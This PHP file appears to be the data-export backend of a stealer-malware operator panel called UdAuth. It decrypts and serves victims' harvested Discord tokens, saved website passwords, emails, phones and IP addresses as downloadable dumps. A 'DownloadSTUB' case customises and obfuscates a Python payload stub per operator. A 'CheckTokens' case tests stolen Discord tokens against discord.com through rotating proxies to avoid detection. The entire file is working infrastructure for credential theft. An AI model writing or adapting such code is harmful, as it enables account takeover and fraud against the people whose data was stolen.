<?php

include '../includes/misc/autoload.phtml';
include '../includes/api/shared/autoload.phtml';

function EncryptHASHING($string, $enckey)
{
    return bin2hex(openssl_encrypt($string, 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16)));
}

function DecryptHASHING($string, $enckey)
{
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16));
}

$conn = \misc\mysql\getConnection();

function CustomStringDecrypt($decryptionKey) {
    global $conn;

    $query = "SELECT * FROM customencryptiondb WHERE stringkey = ?";
    $stmt = $conn->prepare($query);

    if ($stmt) {
        $stmt->bind_param("s", $decryptionKey);
        $stmt->execute();
        $result = $stmt->get_result();

        if ($result->num_rows > 0) {
            $row = $result->fetch_assoc();
            return $row['stringraw'];
        }
    }

    return false;
}

session_start();

if ($_SESSION['role'] == "Reseller") {
    die("Resellers can't access this.");
}

$type = $_POST['type'] ?? $_GET['type'];

$query = misc\mysql\query("select admin from accounts where username = ?", [$_SESSION['username']]);
$row = mysqli_fetch_array($query->result);

$isAdmin = ($row['admin'] == 1);

switch ($type)
{
    case 'FortniteUserDB': 
        $jsonarray = json_encode(
            array(
                "accounts" => array()
            )
        );
        
        $jsondata = json_decode($jsonarray);
        
        $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` WHERE `authentication` = ?", [$_SESSION['ownerid']]);
        
        while ($row = mysqli_fetch_array($useraccountquery->result)) {
            $creation_time = $row['creation_time'];
            $useraccountjson = array(
                "username" => DecryptHASHING($row["username"], $creation_time),
                "ip_address" => DecryptHASHING($row["ip_address"], $creation_time),
                "token" => DecryptHASHING($row["token"], $creation_time),
                "nitro" => $row["nitro"],
                "email" => DecryptHASHING($row["email"], $creation_time),
                "phone" => DecryptHASHING($row["phone"], $creation_time),
                "creation_time" => $row["creation_time"],
                "authentication" => $row["authentication"],
                "valid" => $row["valid"],
                "has_billing" => (int)$row["has_billing"],
                "badges" => $row["badges"],
                "high_value" => (int)$row["high_value"],
            );
        
            array_push($jsondata->accounts, $useraccountjson);
        }
        
        
        $newjson = json_encode($jsondata);
        
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="UdAuthUserAccounts.json"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($newjson));
        
        
        die($newjson);
    case 'FortniteUserDBPasswords': 
        $jsonarray = json_encode(
            array(
                "passwords" => array()
            )
        );
        
        $jsondata = json_decode($jsonarray);
        
        $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdbpasswords` WHERE `authentication` = ?", [$_SESSION['ownerid']]);
        
        while ($row = mysqli_fetch_array($useraccountquery->result)) {
            $creation_time = $row["creation_time"];
            $useraccountjson = array(
                "website" => DecryptHASHING($row["website"], $creation_time),
                "username" => DecryptHASHING($row["username"], $creation_time),
                "password" => DecryptHASHING($row["password"], $creation_time),
                "creation_time" => $creation_time,
                "authentication" => $row["authentication"]
            );
        
            array_push($jsondata->passwords, $useraccountjson);
        }
        
        
        $newjson = json_encode($jsondata);
        
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="UdAuthUserPasswords.json"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($newjson));
        
        
        die($newjson);
    case 'FortniteUserTokens': 
        $tokens = array();
    

        if ($isAdmin) {
            $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` ORDER BY `id` DESC");
        } else {
            $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` WHERE `authentication` = ? ORDER BY `id` DESC", [$_SESSION['ownerid']]);
        }
        
        while ($row = mysqli_fetch_array($useraccountquery->result)) {
            $creation_time = $row['creation_time'];
            $usertoken = DecryptHASHING($row["token"], $creation_time);
            
            $tokens[] = $usertoken;
        }
        
        $tokenText = implode("\n", $tokens);
        
        header('Content-Description: File Transfer');
        header('Content-Type: text/plain');
        header('Content-Disposition: attachment; filename="Tokens.txt"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($tokenText));
        
        die($tokenText);
    case 'FortniteUserDBAccounts': 
        $accounts = array();
    

        if ($isAdmin) {
            $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdbpasswords` ORDER BY `id` DESC");
        } else {
            $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdbpasswords` WHERE `authentication` = ? ORDER BY `id` DESC", [$_SESSION['ownerid']]);
        }
        
        while ($row = mysqli_fetch_array($useraccountquery->result)) {
            $creation_time = $row['creation_time'];
            $userwebsite = DecryptHASHING($row["website"], $creation_time);
            $userusername = DecryptHASHING($row["username"], $creation_time);
            $userpassword = DecryptHASHING($row["password"], $creation_time);

            $useraccount = $userwebsite . ":" . $userusername . ":" . $userpassword; 
            
            $accounts[] = $useraccount;
        }
        
        $accountText = implode("\n", $accounts);
        
        header('Content-Description: File Transfer');
        header('Content-Type: text/plain');
        header('Content-Disposition: attachment; filename="Accounts.txt"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($accountText));
        
        die($accountText);
    case 'FortniteUserDBDownloadsTXT': 
        $downloads = array();
    

        if ($isAdmin) {
            $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdbdownloads` ORDER BY `id` DESC");
        } else {
            $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdbdownloads` WHERE `authentication` = ? ORDER BY `id` DESC", [$_SESSION['ownerid']]);
        }
        
        while ($row = mysqli_fetch_array($useraccountquery->result)) {
            $creation_time = $row['creation_time'];
            $userurl = DecryptHASHING($row["url"], $creation_time);
            $userpath = DecryptHASHING($row["path"], $creation_time);

            $userdownload = $userurl . ":" . $userpath;
            
            $downloads[] = $userdownload;
        }
        
        $downloadText = implode("\n", $downloads);
        
        header('Content-Description: File Transfer');
        header('Content-Type: text/plain');
        header('Content-Disposition: attachment; filename="Downloads.txt"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($downloadText));
        
        die($downloadText);
    
    case 'FortniteUserDBDownloads': 
        $jsonarray = json_encode(
            array(
                "downloads" => array()
            )
        );
        
        $jsondata = json_decode($jsonarray);
        
        $useraccountquery = misc\mysql\query("SELECT * FROM `fortnitecomuserdbdownloads` WHERE `authentication` = ?", [$_SESSION['ownerid']]);
        
        while ($row = mysqli_fetch_array($useraccountquery->result)) {
            $creation_time = $row["creation_time"];
            $useraccountjson = array(
                "url" => DecryptHASHING($row["url"], $creation_time),
                "path" => DecryptHASHING($row["path"], $creation_time),
                "creation_time" => $creation_time,
                "authentication" => $row["authentication"]
            );
        
            array_push($jsondata->downloads, $useraccountjson);
        }
        
        
        $newjson = json_encode($jsondata);
        
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="UdAuthUserDownloads.json"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($newjson));
        
        
        die($newjson);
    case 'DownloadSTUB': 
        $originalFile = __DIR__ . '/aejgojiageoijjioagijo.py';
        $originalContents = file_get_contents($originalFile);
        
        if ($originalContents === false) {
            dashboard\primary\error("Failed to read the original Python file.");
        }
        
        $modifiedContents = str_replace('AUTHENTICATION_HERE', $_SESSION['ownerid'], $originalContents);
    
        $randomString = misc\etc\generateRandomString_UPPERCASE(5);
        
        $newFileName = $randomString . '-' . $_SESSION['ownerid'] . '.py';
        
        $newFilePath = __DIR__ . '/' . $newFileName;
        
        if (file_put_contents($newFilePath, $modifiedContents) === false) {
            $error = error_get_last();
            dashboard\primary\error("Failed to write to the new Python file. Error: " . $error['message']);
        }
    
        $obfuscatedFilePath = (str_replace('.py', '', $newFilePath) . '_OBFUSCATED.py');
        $obfuscationScript = 'obfuscation.py';
        $inputFile = escapeshellarg($newFilePath);
        $outputFile = escapeshellarg($obfuscatedFilePath);
        $command = "python3 $obfuscationScript -i $inputFile -o $outputFile -s 1";
        
        exec($command . " 2>&1", $output, $returnVar);
        
        if ($returnVar !== 0) {
            dashboard\primary\error("Obfuscation script failed. Output: " . addslashes($outputStr));
        }
    
        if (!unlink($newFilePath)) {
            die("Failed to delete the .py file.");
        }
    
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($obfuscatedFilePath));
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($originalContents));

        die($originalContents);
    case 'CheckTokens':
        $validtokens = array();

        $key = $_POST['key'] ?? $_GET['key'];

        $content = DecryptHASHING(CustomStringDecrypt($key), "s");

        $lines = explode(PHP_EOL, $content);
        $lineid = 0;
        $proxy = json_decode(api\shared\primary\GetProxy(), true);

        foreach ($lines as $line) {
            $lineid++;
            if (!empty($line)) {
                $headers = [ "Authorization: $line" ];
            
                $url = "https://discord.com/api/v9/users/@me";

                if ($lineid >= 10) { 
                    $new_proxy = json_decode(api\shared\primary\GetProxy(), true); 
                    if (isset($new_proxy['proxy_address'])) {
                        $proxy = $new_proxy;
                    }
                    $lineid = 0;
                }

                // Ensure proxy is valid
                if (!isset($proxy['proxy_address'])) {
                    // Try fetch one more time
                    $proxy = json_decode(api\shared\primary\GetProxy(), true);
                    if (!isset($proxy['proxy_address'])) {
                        continue; // Skip check to protect IP
                    }
                }

                $response = api\shared\primary\SendRequestWithProxy($proxy, $url, $headers);
            
                $ResponseArray = json_decode($response, true);
                if (isset($ResponseArray['id']) && $ResponseArray['id'] !== "None")
                {
                    $validtokens[] = $line;
                }
            }
        }

        $downloadText = implode("\n", $validtokens);

        header('Content-Description: File Transfer');
        header('Content-Type: text/plain');
        header('Content-Disposition: attachment; filename="Valid.txt"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($downloadText));
        die($downloadText);
}

if (!isset($_SESSION['app'])) {
    die("Application not selected.");
}

switch ($type) {
    case 'users':
       $jsonarray = json_encode(
            array(
                "users" => array(),
                "subscription" => array()
            )
        );
        
        $jsondata = json_decode($jsonarray);
        
        $userquery = misc\mysql\query("SELECT * FROM `users` WHERE `app` = ?", [$_SESSION['app']]);
        
        while ($row = mysqli_fetch_array($userquery->result)) {
        
            $userjson = array(
                "username" => $row["username"],
                "email" => $row["email"],
                "password" => $row["password"],
                "hwid" => $row["hwid"],
                "banned" => $row["banned"],
                "ip" => $row["ip"]
            );
        
            array_push($jsondata->users, $userjson);
        }
        
        $subscriptionquery = misc\mysql\query("SELECT * FROM `subs` WHERE `app` = ? ", [$_SESSION['app']]);
        
        while ($row = mysqli_fetch_array($subscriptionquery->result)) {
        
            $subjson = array(
                "user" => $row["user"],
                "subscription" => "default",
                "expiry" => $row["expiry"]
            );
        
            array_push($jsondata->subscription, $subjson);
        }
        
        $newjson = json_encode($jsondata);
        
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="UdAuthUsers.json"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($newjson));
        
        
        die($newjson);   
    case 'licenses':
       $query = misc\mysql\query("SELECT * FROM `keys` WHERE `app` = ?",[$_SESSION['app']]);

        // Create an array to hold the keys
        $keysArray = array();
        
        while ($row = mysqli_fetch_array($query->result)) {
            // Add each key to the array
            $keysArray[] = array(
                "key" => $row['key'],
                "level" => $row['level'],
                "expiry" => $row['expires'] / 86400
            );
        }
        
        // Convert the array to a JSON string
        $jsonData = json_encode($keysArray);
        
        header('Content-Description: File Transfer');
        header('Content-Type: application/json'); // Set the content type to JSON
        header('Content-Disposition: attachment; filename="UdAuthKeys.json"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($jsonData));
        
        echo $jsonData;
        
        die($stringData);
    case 'logs': 
        $jsonarray = json_encode(
            array(
                "logs" => array()
            )
        );
        
        $jsondata = json_decode($jsonarray);
        
        $userlogquery = misc\mysql\query("SELECT * FROM `logs` WHERE `logapp` = ?", [$_SESSION['app']]);
        
        while ($row = mysqli_fetch_array($userlogquery->result)) {
        
            $userlogjson = array(
                "logdate" => $row["logdate"],
                "logdata" => $row["logdata"],
                "credential" => $row["credential"],
                "pcuser" => $row["pcuser"]
            );
        
            array_push($jsondata->logs, $userlogjson);
        }
        
        
        $newjson = json_encode($jsondata);
        
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="UdAuthUserLogs.json"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($newjson));
        
        
        die($newjson);     
    case 'auditLog':
        $jsonarray = json_encode(
            array(
                "auditLog" => array()
            )
        );
        
        $jsondata = json_decode($jsonarray);
        
        $userquery = misc\mysql\query("SELECT * FROM `auditLog` WHERE `app` = ?", [$_SESSION['app']]);
        
        while ($row = mysqli_fetch_array($userquery->result)) {
        
            $userjson = array(
                "id" => $row["id"],
                "user" => $row["user"],
                "event" => $row["event"],
                "time" => $row["time"],
            );
        
            array_push($jsondata->auditLog, $userjson);
        }
        
        
        $newjson = json_encode($jsondata);
        
        header('Content-Description: File Transfer');
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="UdAuthAuditLogs.json"');
        header('Expires: 0');
        header('Cache-Control: must-revalidate');
        header('Pragma: public');
        header('Content-Length: ' . strlen($newjson));
        
        die($newjson);

    default:
        echo 'Invalid Type or Type does not Exist';
}
